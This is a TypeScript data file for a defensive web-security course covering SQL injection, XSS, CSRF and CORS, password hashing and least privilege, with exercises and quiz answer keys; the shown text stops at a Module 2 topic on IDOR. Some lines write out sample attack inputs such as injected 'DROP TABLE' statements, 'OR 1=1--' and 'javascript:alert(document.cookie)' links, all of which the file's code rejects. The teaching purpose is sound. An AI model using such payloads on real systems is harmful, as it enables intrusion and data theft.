import type { CurriculumModule, ProjectItem } from '../../../types/curriculum';
import { buildRichCourseModules } from '../richTopicBuilder';

export const batch6CybersecurityCourse: { modules: CurriculumModule[]; projects: ProjectItem[] } = {
  modules: buildRichCourseModules('JavaScript', 'js', [
    {
      id: 'sec-m1-foundations',
      title: 'Module 1: Security Foundations, CIA Triad & Web Defenses',
      description: 'Understand CIA triad principles, OWASP Top-10 risk awareness, defense-in-depth input validation, and core browser protections.',
      topics: [
        {
          id: 'sec-owasp',
          title: 'OWASP Top 10 & SQL Injection Parameterization',
          chapterTitle: 'OWASP Top 10 & Parameterized Queries',
          difficulty: 'Beginner',
          estimatedMinutes: 17,
          subtopics: ['Broken Access Control #1', 'SQL String Concatenation Trap', 'Prepared Statements', 'Allowlist Validation'],
          shortSummary: 'Master the OWASP Top-10 landscape and stop SQL Injection completely by binding untrusted user input exclusively as typed query parameters.',
          whyImportant: 'Interpolating `req.body.email` directly inside SQL strings turns any input containing `OR 1=1--` into full database takeover.',
          realWorldUse: 'Writing strictly parameterized SQL queries (`$1, $2` / `?`) paired with schema allowlist validation.',
          explanation: [
            'The **OWASP Top 10** highlights top real-world web failures — led by **Broken Access Control** (`IDOR`), **Cryptographic Failures**, and **Injection (SQLi / XSS)**.',
            '**SQL Injection** arises when code mixes query structure and untrusted data into one concatenated string. **Prepared Statements (Parameterized Queries)** ship the compiled SQL command template separately from untrusted bound parameter values so inputs can NEVER execute as SQL syntax!'
          ],
          howItWorks: 'Pass query placeholders (`$1, $2`) plus an external parameter tuple to the database driver, and restrict dynamic `ORDER BY` column names via strict allowlist `Set` lookups (identifiers cannot be SQL-parameterized!).',
          syntax: '// VULNERABLE: `SELECT * FROM users WHERE email = \'${email}\'`\n// SAFE:       db.query("SELECT * FROM users WHERE email = $1", [email])',
          keyRules: [
            'NEVER concatenate or template-interpolate request variables into SQL strings.',
            'Because table/column names (`ORDER BY col`) cannot bind as `$1` parameters, validate them against an explicit server-side `Set` allowlist!',
            'Treat `admin`-only and public routes uniformly with zero SQL-filtering bypass flags.'
          ],
          commonMistakes: [
            'Writing fragile regex blocklists (`input.replace(/SELECT|DROP/gi, "")`) instead of real Prepared Statements (`SESELECTLECT` or mixed encoding bypasses regex easily!).'
          ],
          terminology: [
            { term: 'SQL Injection (SQLi)', definition: 'Vulnerability allowing untrusted input to alter SQL command syntax instead of remaining literal data.' },
            { term: 'Prepared Statement', definition: 'DB protocol separating SQL syntax parsing cleanly from strongly bound parameter values.' },
            { term: 'Allowlist (vs Blocklist)', definition: 'Permitting strictly known valid tokens (`new Set(["price","date"])`) rather than trying to strip all bad strings.' }
          ],
          code: `const ALLOWED_SORT = new Set(['created_at', 'price', 'name']);
function buildSafeQuery(sortCol, userEmail) {
  const col = ALLOWED_SORT.has(sortCol) ? sortCol : 'created_at';
  return { sql: \`SELECT id, email FROM users WHERE email = $1 ORDER BY \${col} DESC\`, params: [userEmail] };
}
console.log(JSON.stringify(buildSafeQuery('price; DROP TABLE users;--', 'a@b.com')));`,
          expectedOutput: `{"sql":"SELECT id, email FROM users WHERE email = $1 ORDER BY created_at DESC","params":["a@b.com"]}`,
          lineByLine: [
            { line: "const col = ALLOWED_SORT.has(sortCol) ? sortCol : 'created_at';", explanation: 'Rejects malicious `ORDER BY` payloads cleanly via strict allowlist fallback.' },
            { line: 'params: [userEmail]', explanation: 'Passes untrusted user strings strictly out-of-band in bound driver parameters.' }
          ],
          exercise: {
            title: 'Dynamic Column Allowlist Guard',
            question: 'Write `safeSortClause(col)` allowing strictly `"name"` or `"date"` (case-exact) and falling back cleanly to `"date"` on injection attempts.',
            requirements: ['Reject arbitrary SQL strings cleanly without regex strips'],
            starterCode: `function safeSortClause(col) {
  // Allow only 'name' or 'date', fallback 'date'
}
console.log(safeSortClause('name'), safeSortClause('name DESC; DROP TABLE u;'));`,
            hint: 'Return `col === "name" ? "name" : "date"`.',
            testCases: [
              { input: '', expectedOutput: 'name date' }
            ],
            solutionCode: `function safeSortClause(col) {
  return col === 'name' ? 'name' : 'date';
}
console.log(safeSortClause('name'), safeSortClause('name DESC; DROP TABLE u;'));`,
            solutionExplanation: 'Fixed allowlists prevent injection completely in non-parameterizable identifier slots.'
          },
          mcqs: [
            { q: 'Why do Prepared Statements (`$1, $2`) stop SQL Injection completely even if user input contains quotes `\' OR 1=1 --`?', opts: ['Regex deletes quotes', 'The DB parses the SQL syntax AST BEFORE seeing bound `$1` parameters purely as literal scalar data', 'Encrypts strings', 'Only allows integers'], ans: 1, exp: 'Data can never alter already-compiled SQL structure.' },
            { q: 'Why cannot dynamic `ORDER BY ${userCol}` use a `$1` SQL parameter directly, and how must you protect it?', opts: ['Not vulnerable to SQLi', 'Identifiers cannot parameterize in SQL syntax; validate strictly against an explicit server-side `Set` allowlist', 'Strip spaces only', 'Use Base64'], ans: 1, exp: 'Only known safe identifier constants should interpolate into queries.' },
            { q: 'Ranked #1 risk in the modern OWASP Top 10:', opts: ['Old CSS rules', 'Broken Access Control (`IDOR`, missing function auth checks)', 'Slow DNS', 'Missing comments'], ans: 1, exp: 'Unauthorized access to peer tenant records dominates real breaches.' },
            { q: 'Why do blocklist sanitizers stripping `"SELECT"` or `"--"` routinely fail?', opts: ['Too fast', 'Nested bypasses (`SELECSELECTT`), comments (`/**/`), and encoding variations evade naive keyword filters easily', 'Breaks UTF-8', 'Locks indexes'], ans: 1, exp: 'Rely on parameterization and strict allowlists, never substring blocklists.' },
            { q: 'Which SQL pattern safely handles variable `IN (...)` ID arrays in Node Postgres?', opts: ['String-joining IDs raw', '`WHERE id = ANY($1)` passing array `[1, 2, 3]` cleanly as a typed bound array parameter', 'Nested eval', 'JSON logs'], ans: 1, exp: 'Keeps query plans cached and injection-proof.' }
          ]
        },
        {
          id: 'sec-xss-csp',
          title: 'Cross-Site Scripting (XSS), Output Encoding & CSP',
          chapterTitle: 'Reflected/Stored XSS, DOM Sinks & Content Security Policy',
          difficulty: 'Beginner',
          estimatedMinutes: 18,
          subtopics: ['Context-Aware Escaping', 'DOM Sinks (`innerHTML`)', 'URL Protocol Traps (`javascript:`)', 'Strict Nonce-Based CSP'],
          shortSummary: 'Block Stored, Reflected, and DOM XSS vulnerabilities by escaping HTML, rejecting `javascript:` links, using safe text DOM APIs, and shipping strict Content Security Policy headers.',
          whyImportant: 'One Stored XSS `<img onerror=...>` or malicious `href="javascript:..."` link runs arbitrary JavaScript inside every victim browser to hijack accounts!',
          realWorldUse: 'Validating `https:` links inside user profiles and locking inline script execution with `Content-Security-Policy`.',
          explanation: [
            '**XSS** happens whenever attacker-controlled strings interpret as executable DOM markup or JS code (`Stored`, `Reflected`, `DOM-based`). React/Vue auto-escape text nodes (`{userText}`), YET developers re-open XSS through `dangerouslySetInnerHTML`, `el.innerHTML = ...`, and **`<a href={userUrl}>`** when `userUrl = "javascript:fetch(...)"`!',
            '**Defense-in-Depth**: encode output via `.textContent`, explicitly allowlist `http:`/`https:` schemes on dynamic URLs (`new URL(s).protocol`), set `HttpOnly` on session cookies, and deploy a **Content Security Policy (`CSP`)** blocking inline un-nonced scripts.'
          ],
          howItWorks: 'Replace HTML sinks (`innerHTML`) with `.textContent`, validate URL protocols cleanly before rendering links/images, and configure strict `Content-Security-Policy` headers.',
          syntax: "Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'; object-src 'none'",
          keyRules: [
            'Even React `{title}` fails to save you if rendered inside `<a href={userWebsite}>` — ALWAYS verify `protocol` equals `http:` or `https:`!',
            'Prefer `.textContent` / `.innerText` over `.innerHTML`; if rich HTML is unavoidable, run an actively updated DOM sanitizer (`DOMPurify`).',
            'Never put `' + "'unsafe-inline'" + '` or `*` in production `CSP script-src` headers.'
          ],
          commonMistakes: [
            'Validating links with `url.includes("http")` (`"javascript://http://..."` bypasses substring checks immediately!).'
          ],
          terminology: [
            { term: 'Stored XSS', definition: 'Malicious payload saved in a database (profile bio/comment) executing inside every viewer’s browser.' },
            { term: 'DOM Sink', definition: 'Dangerous API (`innerHTML`, `eval`, `document.write`) interpreting strings directly as markup or code.' },
            { term: 'Content Security Policy (CSP)', definition: 'HTTP response header telling browsers strictly which script origins and nonces are allowed to execute.' }
          ],
          code: `function sanitizeExternalUrl(raw) {
  try {
    const parsed = new URL(raw);
    if (parsed.protocol === 'https:' || parsed.protocol === 'http:') return parsed.href;
  } catch {}
  return '#blocked';
}
console.log(sanitizeExternalUrl('https://codepulse.dev/docs'));
console.log(sanitizeExternalUrl('javascript:alert(document.cookie)'));`,
          expectedOutput: `https://codepulse.dev/docs
#blocked`,
          lineByLine: [
            { line: "if (parsed.protocol === 'https:' || parsed.protocol === 'http:')", explanation: 'Parses URL natively to block `javascript:`, `data:`, and `vbscript:` injection schemes.' }
          ],
          exercise: {
            title: 'HTML Entity Context Escaper',
            question: 'Write `escapeHtml(str)` replacing `&`, `<`, `>`, `"`, `\'` with `&amp;`, `&lt;`, `&gt;`, `&quot;`, `&#39;` cleanly.',
            requirements: ['Replace ampersand `&` FIRST so escaped entities do not double-escape'],
            starterCode: `function escapeHtml(str) {
  // Replace &, <, >, ", ' cleanly
}
console.log(escapeHtml('<script>alert("hi")</script>'));`,
            hint: 'Use a lookup map `{"&":"&amp;","<":"&lt;",">":"&gt;","\\"":"&quot;","\'":"&#39;"}` inside `.replace(/[&<>"\']/g, ch => map[ch])`.',
            testCases: [
              { input: '', expectedOutput: '&lt;script&gt;alert(&quot;hi&quot;)&lt;/script&gt;' }
            ],
            solutionCode: `function escapeHtml(str) {
  const map = { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' };
  return str.replace(/[&<>"']/g, ch => map[ch]);
}
console.log(escapeHtml('<script>alert("hi")</script>'));`,
            solutionExplanation: 'Single-pass regex replacement converts all 5 HTML context breakers safely.'
          },
          mcqs: [
            { q: 'Which JSX React element STILL exposes Stored XSS even though React auto-escapes `{bio}`?', opts: ['`<p>{bio}</p>`', '`<a href={userWebsite}>Profile</a>` when user submits `"javascript:alert(1)"`!', '`<span>{name}</span>`', '`<input value={v} />`'], ans: 1, exp: 'Always validate URL schemes (`http:`/`https:`) before binding `href` or `src`!' },
            { q: 'Why does `url.includes("https://")` fail to stop `javascript:` XSS?', opts: ['Case sensitivity', 'Payload `"javascript:alert(1)//https://"` satisfies substring matching while executing JS on click!', 'Broken TLS', 'Invalid DNS'], ans: 1, exp: 'Parse with `new URL()` and verify `parsed.protocol` explicitly.' },
            { q: 'Does setting `HttpOnly` on a session cookie STOP XSS completely?', opts: ['Yes, 100%', 'No — it stops `document.cookie` exfiltration, yet an XSS payload can still execute authenticated `fetch()` actions inside the victim session!', 'Blocks SQLi', 'Removes CSP'], ans: 1, exp: 'Prevent XSS execution itself cleanly; `HttpOnly` is a crucial defense-in-depth layer.' },
            { q: 'Strictest modern CSP protection against injected `<script>` tags:', opts: ['`script-src * \'unsafe-inline\'`', '`script-src \'self\' \'nonce-RANDOM\'` (cryptographic per-response nonce + `object-src \'none\'`)', 'Disabled CSP', '`default-src *`'], ans: 1, exp: 'Blocks inline un-nonced event handlers and rogue third-party scripts.' },
            { q: 'Why insert plain user comments via `el.textContent = comment` instead of `el.innerHTML = comment`?', opts: ['Faster CSS', '`textContent` renders characters strictly as literal visible text without HTML DOM parsing', 'Auto-saves SQL', 'Adds fonts'], ans: 1, exp: 'Neutralizes HTML injection cleanly at the DOM layer.' }
          ]
        },
        {
          id: 'sec-csrf-samesite',
          title: 'Cross-Site Request Forgery (CSRF), SameSite Cookies & CORS',
          chapterTitle: 'CSRF Tokens, SameSite & CORS Boundaries',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['How Cross-Site Form Auto-Submits Work', 'SameSite Lax vs Strict vs None', 'CSRF Synchronizer Tokens', 'Why CORS Is NOT Anti-CSRF Server Auth'],
          shortSummary: 'Distinguish CSRF from CORS cleanly, lock state-changing cookies with `SameSite=Lax` + CSRF tokens, and avoid wild-card credential leaks.',
          whyImportant: 'Believing "our CORS policy blocks evil.com, so state-changing POST forms are safe" exposes simple POST endpoints to immediate CSRF attacks!',
          realWorldUse: 'Configuring `Set-Cookie: sid=...; HttpOnly; Secure; SameSite=Lax` alongside origin/CSRF verification on mutations.',
          explanation: [
            '**CSRF** tricks a victim’s browser (logged into `bank.com`) into automatically submitting a hidden POST form or image request from `evil.com` — the browser attaches cookies automatically! **CORS only blocks `evil.com` JS from READING the response**; browsers STILL send simple form POSTs unless defended!',
            'Defend with **`SameSite=Lax`** (blocks cross-site POST cookies cleanly while keeping top-level Google link redirects working!), **unpredictable per-session CSRF tokens** verified server-side, or custom `Authorization: Bearer` headers (not auto-sent by browser forms).'
          ],
          howItWorks: 'Set cookies strictly `HttpOnly; Secure; SameSite=Lax`, never perform mutations on `GET` links (`GET /logout` or `GET /delete`), and verify Origin / CSRF token on POST/PUT/DELETE routes.',
          syntax: 'Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Lax; Path=/\nCORS Safe Rule: NEVER pair Access-Control-Allow-Origin: * with Credentials: true',
          keyRules: [
            'NEVER alter database state on HTTP `GET` endpoints (images `<img src="/api/delete">` fire silently cross-site even under `SameSite=Lax`!).',
            '`Access-Control-Allow-Origin: *` or blindly echoing arbitrary `req.headers.origin` WITH `Access-Control-Allow-Credentials: true` lets ANY external site read private user API data!',
            'CORS protects reading responses in JS — it does NOT stop server-side execution of browser-submitted cross-origin forms without preflight/tokens.'
          ],
          commonMistakes: [
            'Echoing `res.setHeader("Access-Control-Allow-Origin", req.headers.origin)` indiscriminately alongside `Access-Control-Allow-Credentials: true` — equivalent to disabling Same-Origin Policy completely!'
          ],
          terminology: [
            { term: 'CSRF (Cross-Site Request Forgery)', definition: 'Forcing an authenticated user’s browser to emit forged cross-origin requests carrying automatic cookies.' },
            { term: 'SameSite=Lax', definition: 'Cookie flag suppressing cookies on cross-site subrequests/POST forms while preserving cookies on top-level navigation links.' },
            { term: 'Origin Allowlist', definition: 'Strict equality check matching incoming `Origin` header strictly against trusted production frontend URLs.' }
          ],
          code: `const TRUSTED_ORIGINS = new Set(['https://app.codepulse.dev', 'https://codepulse.dev']);
function corsHeaders(reqOrigin) {
  if (!TRUSTED_ORIGINS.has(reqOrigin)) return { allowed: false };
  return { allowed: true, acao: reqOrigin, credentials: true };
}
console.log(JSON.stringify(corsHeaders('https://app.codepulse.dev')));
console.log(JSON.stringify(corsHeaders('https://evil-codepulse.com')));`,
          expectedOutput: `{"allowed":true,"acao":"https://app.codepulse.dev","credentials":true}
{"allowed":false}`,
          lineByLine: [
            { line: 'if (!TRUSTED_ORIGINS.has(reqOrigin)) return { allowed: false };', explanation: 'Matches exact trusted origins rather than naive prefix/substring checks or dynamic mirroring.' }
          ],
          exercise: {
            title: 'Mutation Method + CSRF Origin Verifier',
            question: 'Return `"ACCEPT"` only when HTTP `method === "POST"` arrives from a trusted `origin` AND carries valid matching `csrfHeader === sessionCsrf`; else `"REJECT_403"`.',
            requirements: ['Verify exact Origin match and constant-string CSRF token equality'],
            starterCode: `function verifyMutation(method, origin, csrfHeader, sessionCsrf) {
  // Accept strictly valid origin + matching CSRF token
}
console.log(verifyMutation('POST', 'https://codepulse.dev', 't1', 't1'), verifyMutation('POST', 'https://evil.com', 't1', 't1'));`,
            hint: 'Ensure `origin === "https://codepulse.dev"` and `Boolean(csrfHeader) && csrfHeader === sessionCsrf`.',
            testCases: [
              { input: '', expectedOutput: 'ACCEPT REJECT_403' }
            ],
            solutionCode: `function verifyMutation(method, origin, csrfHeader, sessionCsrf) {
  if (method !== 'POST') return 'REJECT_403';
  if (origin !== 'https://codepulse.dev') return 'REJECT_403';
  if (!csrfHeader || csrfHeader !== sessionCsrf) return 'REJECT_403';
  return 'ACCEPT';
}
console.log(verifyMutation('POST', 'https://codepulse.dev', 't1', 't1'), verifyMutation('POST', 'https://evil.com', 't1', 't1'));`,
            solutionExplanation: 'Combines origin binding cleanly with secret session CSRF tokens.'
          },
          mcqs: [
            { q: 'Why does reflecting `Access-Control-Allow-Origin: ${req.headers.origin}` indiscriminately with `Credentials: true` break security catastrophically?', opts: ['Slows TLS', 'Lets ANY malicious website issue authenticated `fetch(..., { credentials: "include" })` and READ private API responses!', 'Breaks CSS', 'Disables HTTPS'], ans: 1, exp: 'Only explicit `TRUSTED_ORIGINS.has(origin)` allowlists may echo origins.' },
            { q: 'Why can a state-changing `GET /account/delete` fail protection even WITH `SameSite=Lax` or standard CORS?', opts: ['No headers', 'Top-level `<a href="...">` navigations from external emails/sites still attach `SameSite=Lax` cookies cleanly on `GET`!', 'CORS deletes POST', 'TLS blocks JSON'], ans: 1, exp: 'Keep `GET` strictly read-only/idempotent; put mutations on `POST`/`DELETE`.' },
            { q: 'Why does storing Bearer tokens purely in `Authorization` headers resist CSRF automatically compared to cookies?', opts: ['Encrypted better', 'Browsers never auto-attach manual JS `Authorization` headers onto hidden cross-site `<form>` submits', 'Shorter strings', 'Works without HTTPS'], ans: 1, exp: 'CSRF abuses automatic ambient browser credential attachment.' },
            { q: 'What cookie flag prevents malicious injected XSS scripts from reading `document.cookie`?', opts: ['`Secure`', '`HttpOnly`', '`SameSite=None`', '`Domain=*`'], ans: 1, exp: '`HttpOnly` locks cookies strictly inside browser network headers.' },
            { q: 'Difference between `SameSite=Strict` and `SameSite=Lax`:', opts: ['Identical', '`Strict` strips cookies even when a user clicks a clean link from Google/email to your site (forcing re-login); `Lax` sends cookies on safe top-level GET navigations while blocking cross-site POSTs', 'Lax breaks images', 'Strict works only on FTP'], ans: 1, exp: '`Lax` preserves normal bookmark/link UX cleanly with strong default CSRF blocking.' }
          ]
        },
        {
          id: 'sec-passwords-secrets',
          title: 'Password Hashing (`Argon2`/`bcrypt`), CSPRNG & Key Hygiene',
          chapterTitle: 'Memory-Hard Password Hashing & Timing-Safe Checks',
          difficulty: 'Beginner',
          estimatedMinutes: 18,
          subtopics: ['Why SHA-256 Fails Passwords', 'Per-User Random Salt', 'Argon2id / bcrypt Work Factor', 'Timing-Safe Constant Comparison'],
          shortSummary: 'Hash user passwords strictly with slow salted memory-hard KDFs (`Argon2id`/`bcrypt`), draw tokens from cryptographic CSPRNGs, and avoid timing leaks on verification.',
          whyImportant: 'Fast hashes like `SHA-256` run billions of guesses/second on consumer GPUs, and plain `===` string comparison leaks HMAC signature bytes over network timing!',
          realWorldUse: 'Hashing passwords with Argon2id, generating reset tokens via `crypto.randomBytes(32)`, and verifying webhooks with `timingSafeEqual`.',
          explanation: [
            '**SHA-256** is designed for ultra-fast file integrity (`10+ billion hashes/sec` on one GPU!). Storing `sha256(password)` or unsalted hashes lets attackers crack databases via Rainbow Tables instantly. **Passwords require intentionally slow, salted, memory-hard Key Derivation Functions**: **`Argon2id`** (top pick) or `bcrypt`/`scrypt`.',
            'Never generate session IDs or API keys with `Math.random()` (predictable PRNG state!) — always use OS CSPRNG (`crypto.randomBytes` / `crypto.getRandomValues`), and compare MAC/token secrets in **constant time** (`timingSafeEqual`) so early mismatches don’t leak matching prefix lengths.'
          ],
          howItWorks: 'Salt uniquely per user (`16+` random bytes stored cleanly alongside hash `$argon2id$...`), tune memory/cost factors to ~100–250ms per login, and use constant-time XOR reduction on secret checks.',
          syntax: '// Password -> Argon2id (salted + slow memory-hard)\n// Session/Reset Token -> 32-byte crypto CSPRNG (store SHA-256 digest in DB!)',
          keyRules: [
            'Never use plain `MD5`, `SHA-1`, or `SHA-256` directly for user passwords — use `Argon2id` or `bcrypt`.',
            'Store the **SHA-256 hash** of password-reset tokens or API keys in your database (so read-only DB leaks cannot immediately forge resets!), only returning the raw token once on creation.',
            'NEVER call `Math.random()` for tokens, OTPs, salts, or IDs meant to be unpredictable.'
          ],
          commonMistakes: [
            'Storing plaintext reset tokens in SQL where any backup leak compromises every pending reset link!',
            'Validating webhook HMAC strings using `sig === expected` instead of constant-time comparison.'
          ],
          terminology: [
            { term: 'Argon2id', definition: 'Modern memory-hard password hashing standard resisting both GPU cracking and cache side-channels.' },
            { term: 'CSPRNG', definition: 'Cryptographically Secure Pseudo-Random Number Generator backed by OS kernel entropy.' },
            { term: 'Timing Side-Channel', definition: 'Information leaked by early-exit string equality returning faster on first byte mismatch than matching prefixes.' }
          ],
          code: `function timingSafeStrEqual(a, b) {
  if (a.length !== b.length) return false;
  let diff = 0;
  for (let i = 0; i < a.length; i++) {
    diff |= a.charCodeAt(i) ^ b.charCodeAt(i);
  }
  return diff === 0;
}
console.log(timingSafeStrEqual('mac_9f2a', 'mac_9f2a'), timingSafeStrEqual('mac_9f2a', 'mac_9f2b'));`,
          expectedOutput: `true false`,
          lineByLine: [
            { line: 'diff |= a.charCodeAt(i) ^ b.charCodeAt(i);', explanation: 'Inspects every single index without short-circuiting early on mismatched bytes.' }
          ],
          exercise: {
            title: 'Password Policy & Breached Pattern Check',
            question: 'Accept passwords strictly when `len >= 12` (NIST SP 800-63B length-focused rule) and NOT matching trivial common lowercase strings (`"password1234"`, `"123456789012"`).',
            requirements: ['Enforce >=12 char length and reject known weak defaults cleanly'],
            starterCode: `function checkPassword(pw) {
  // Return 'STRONG' or 'WEAK'
}
console.log(checkPassword('password1234'), checkPassword('correct-horse-battery-staple'));`,
            hint: 'Check `pw.length >= 12 && !["password1234", "123456789012"].includes(pw.toLowerCase())`.',
            testCases: [
              { input: '', expectedOutput: 'WEAK STRONG' }
            ],
            solutionCode: `function checkPassword(pw) {
  const weak = new Set(['password1234', '123456789012', 'qwerty123456']);
  if (pw.length < 12 || weak.has(pw.toLowerCase())) return 'WEAK';
  return 'STRONG';
}
console.log(checkPassword('password1234'), checkPassword('correct-horse-battery-staple'));`,
            solutionExplanation: 'Aligns with modern NIST guidelines prioritizing long passphrases + breached blocklists over arbitrary `#!` composition rules.'
          },
          mcqs: [
            { q: 'Why MUST password storage use Argon2id/bcrypt instead of SHA-256 even with random salt?', opts: ['SHA-256 throws errors', 'GPUs test billions of salted SHA-256 guesses per second easily, whereas memory-hard Argon2id makes cracking slow and costly', 'Bcrypt uses shorter fields', 'SHA-256 breaks ASCII'], ans: 1, exp: 'GPU resistance requires deliberate memory + time cost per hash.' },
            { q: 'Safe storage strategy for high-entropy 32-byte API keys / reset tokens inside your SQL table:', opts: ['Plaintext string', 'Store `sha256(token)` fast hash in SQL so DB read dumps cannot replay active tokens cleanly', 'Encrypt with `"secret"`', 'Email plaintext weekly'], ans: 1, exp: 'High-entropy 256-bit random tokens cannot be brute-forced offline like human passwords, so fast SHA-256 lookup is both fast and safe!' },
            { q: 'Why NEVER use `Math.random()` to generate password reset tokens or session IDs?', opts: ['Returns floats', 'PRNG seed state (`xorshift128+`) can be mathematically recovered from observed outputs to predict future tokens!', 'Blocked in Safari', 'Too slow'], ans: 1, exp: 'Use `crypto.randomBytes` / `crypto.getRandomValues` CSPRNG exclusively.' },
            { q: 'What bug does `timingSafeEqual` eliminate when validating webhook HMAC signatures?', opts: ['UTF-8 crashes', 'Early-return `===` leaking how many leading hex bytes matched via tiny timing differences', 'CORS failure', 'Cookie loss'], ans: 1, exp: 'Constant-time comparison takes identical cycles regardless of mismatch position.' },
            { q: 'Purpose of adding a unique random per-user **Salt** inside every hashed password:', opts: ['Encrypts username', 'Ensures identical passwords (`123456`) produce completely distinct hashes, defeating global precomputed Rainbow Tables', 'Speeds login', 'Shrinks disk'], ans: 1, exp: 'Forces attackers to crack every user individually from scratch.' }
          ]
        },
        {
          id: 'sec-cia-threat-modeling',
          title: 'CIA Triad, Least Privilege & Defense in Depth',
          chapterTitle: 'Principle of Least Privilege & Security Layers',
          difficulty: 'Beginner',
          estimatedMinutes: 15,
          subtopics: ['Confidentiality / Integrity / Availability', 'Principle of Least Privilege', 'Zero Trust Boundaries', 'Fail-Closed Auth Guards'],
          shortSummary: 'Apply Confidentiality, Integrity, Availability, Fail-Closed defaults, and Least Privilege permissions across every API, database role, and service.',
          whyImportant: 'Connecting production web servers to PostgreSQL as superuser `postgres` turns any SQL/code flaw into immediate cluster destruction.',
          realWorldUse: 'Running web APIs as restricted DB roles without `DROP` permissions and defaulting auth middleware to deny (`403`).',
          explanation: [
            'Information security rests on three pillars: **Confidentiality** (authorized eyes only — TLS/RBAC), **Integrity** (no unauthorized tampering — signatures/ACLs/ACID), and **Availability** (systems stay reachable under load/attack — rate limits/replicas).',
            '**Fail Closed** guarantees bugs or missing config reject access (`403`) instead of accidentally waiving auth (`if (err) allow`), while **Least Privilege** strips unnecessary DB superuser, cloud IAM `*`, and container root rights.'
          ],
          howItWorks: 'Give microservices narrow DB permissions (`SELECT, INSERT, UPDATE` without schema DDL), enforce deny-by-default RBAC matrices, and layer firewall + auth + validation checks cleanly.',
          syntax: '// Fail-Open Bug: if (role === "admin") ... -> else forgot return!\n// Fail-Closed:    default allow = false; explicitly verify token & permissions before work',
          keyRules: [
            'Default every authorization policy to **DENY (`false`)** unless an explicit verified rule grants access.',
            'Never grant runtime app containers `root` UID or SQL `SUPERUSER` rights.',
            'Log all failed login spikes, permission denials, and privilege escalations cleanly without passwords inside logs.'
          ],
          commonMistakes: [
            'Writing `allowAdmin()` middleware without returning immediately after `res.status(403).send()`, letting downstream code still execute!'
          ],
          terminology: [
            { term: 'Fail-Closed Default', definition: 'Ensuring missing config, unhandled errors, or unknown roles result cleanly in access denial (`403`), never accidental bypass.' },
            { term: 'Principle of Least Privilege', definition: 'Granting every human, container, and SQL role strictly minimal permissions needed for its job.' },
            { term: 'Defense in Depth', definition: 'Stacking independent security controls (Edge WAF + Rate Limit + Auth + Parameterized SQL + Least-Priv DB role).' }
          ],
          code: `function authorizeAction(userRole, resourcePerm, roleMatrix) {
  if (!userRole || !roleMatrix[userRole]) return '403_FAIL_CLOSED';
  return roleMatrix[userRole].includes(resourcePerm) ? '200_ALLOW' : '403_DENIED';
}
const matrix = { viewer: ['read'], editor: ['read', 'write'] };
console.log(authorizeAction('viewer', 'write', matrix), authorizeAction('unknown', 'read', matrix));`,
          expectedOutput: `403_DENIED 403_FAIL_CLOSED`,
          lineByLine: [
            { line: "if (!userRole || !roleMatrix[userRole]) return '403_FAIL_CLOSED';", explanation: 'Denies unknown/null roles immediately by default before permission lookup.' }
          ],
          exercise: {
            title: 'Least-Privilege IAM Policy Auditor',
            question: 'Flag dangerous IAM policies containing action `"*"` or resource `"*"` (`wildcard`) as `"VIOLATES_LEAST_PRIVILEGE"`, else `"SCOPED"`.',
            requirements: ['Catch over-permissive cloud wildcard grants automatically'],
            starterCode: `function auditPolicy(pol) {
  // Return 'VIOLATES_LEAST_PRIVILEGE' or 'SCOPED'
}
console.log(auditPolicy({ action: 's3:GetObject', resource: 'arn:aws:s3:::uploads/*' }), auditPolicy({ action: '*', resource: '*' }));`,
            hint: 'Return `(pol.action === "*" || pol.resource === "*") ? "VIOLATES_LEAST_PRIVILEGE" : "SCOPED"`.',
            testCases: [
              { input: '', expectedOutput: 'SCOPED VIOLATES_LEAST_PRIVILEGE' }
            ],
            solutionCode: `function auditPolicy(pol) {
  return pol.action === '*' || pol.resource === '*' ? 'VIOLATES_LEAST_PRIVILEGE' : 'SCOPED';
}
console.log(auditPolicy({ action: 's3:GetObject', resource: 'arn:aws:s3:::uploads/*' }), auditPolicy({ action: '*', resource: '*' }));`,
            solutionExplanation: 'Automated IAM checks block global `"*"` wildcards before deployment.'
          },
          mcqs: [
            { q: 'Why enforce Fail-Closed authorization defaults on every API gateway route?', opts: ['Faster routing', 'If middleware misses a branch or encounters unknown roles, default rejects `403` cleanly instead of accidentally passing!', 'Skips TLS', 'Smaller JSON'], ans: 1, exp: 'Deny-by-default eliminates accidental open-door endpoints.' },
            { q: 'Least Privilege in PostgreSQL microservice configuration recommends connecting the web app as:', opts: ['`postgres` superuser', 'A dedicated app role with `SELECT/INSERT/UPDATE` only on app tables (no `SUPERUSER` or `DROP DATABASE`)', 'Public anonymous role', 'Admin OS root'], ans: 1, exp: 'Limits damage if application memory or credentials are compromised.' },
            { q: 'Which CIA pillar defends primarily against DDoS traffic floods knocking services offline?', opts: ['Confidentiality', 'Integrity', 'Availability', 'Non-repudiation'], ans: 2, exp: 'Availability preserves reliable responsive access.' },
            { q: 'What expresses Defense in Depth accurately?', opts: ['One giant firewall only', 'Layering independent safeguards (WAF + HTTPS + RBAC + Prepared SQL + Least-Priv IAM) so bypassing one layer does not yield instant compromise', 'No passwords', 'Public S3 buckets'], ans: 1, exp: 'Independent barriers absorb single-point bugs.' },
            { q: 'Why does `verifyAdmin(req)` without `return` after `res.status(403).end()` risk major security bypasses?', opts: ['CSS breaks', 'Remaining route handler lines execute `db.delete(...)` asynchronously even after sending 403 headers!', 'Stops Node server', 'Clears DNS'], ans: 1, exp: 'Always terminate rejected requests cleanly via early `return`.' }
          ]
        }
      ]
    },
    {
      id: 'sec-m2-auth-sessions',
      title: 'Module 2: Authentication, Authorization & Session Security',
      description: 'Close IDOR/BOLA access flaws, implement safe JWT/OAuth2 PKCE flows, guard logins against brute-force credential stuffing, and manage cookies cleanly.',
      topics: [
        {
          id: 'sec-authz-idor',
          title: 'Broken Access Control, IDOR (BOLA) & Multi-Tenant Guards',
          chapterTitle: 'Defeating IDOR / Object-Level Authorization Flaws',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['Authentication vs Authorization', 'Horizontal Privilege Escalation (IDOR)', 'Vertical Admin Bypass', 'Mass Assignment Fields'],
          shortSummary: 'Eliminate IDOR (`?orderId=102`) and Mass Assignment bugs by binding ownership (`WHERE id = $1 AND user_id = $2`) strictly from server sessions and allowlisting writable fields.',
          whyImportant: 'IDOR (Broken Object-Level Authorization) lets any logged-in user simply increment `orderId=101 -> 102` and download every customer’s invoice if handlers forget checking ownership!',
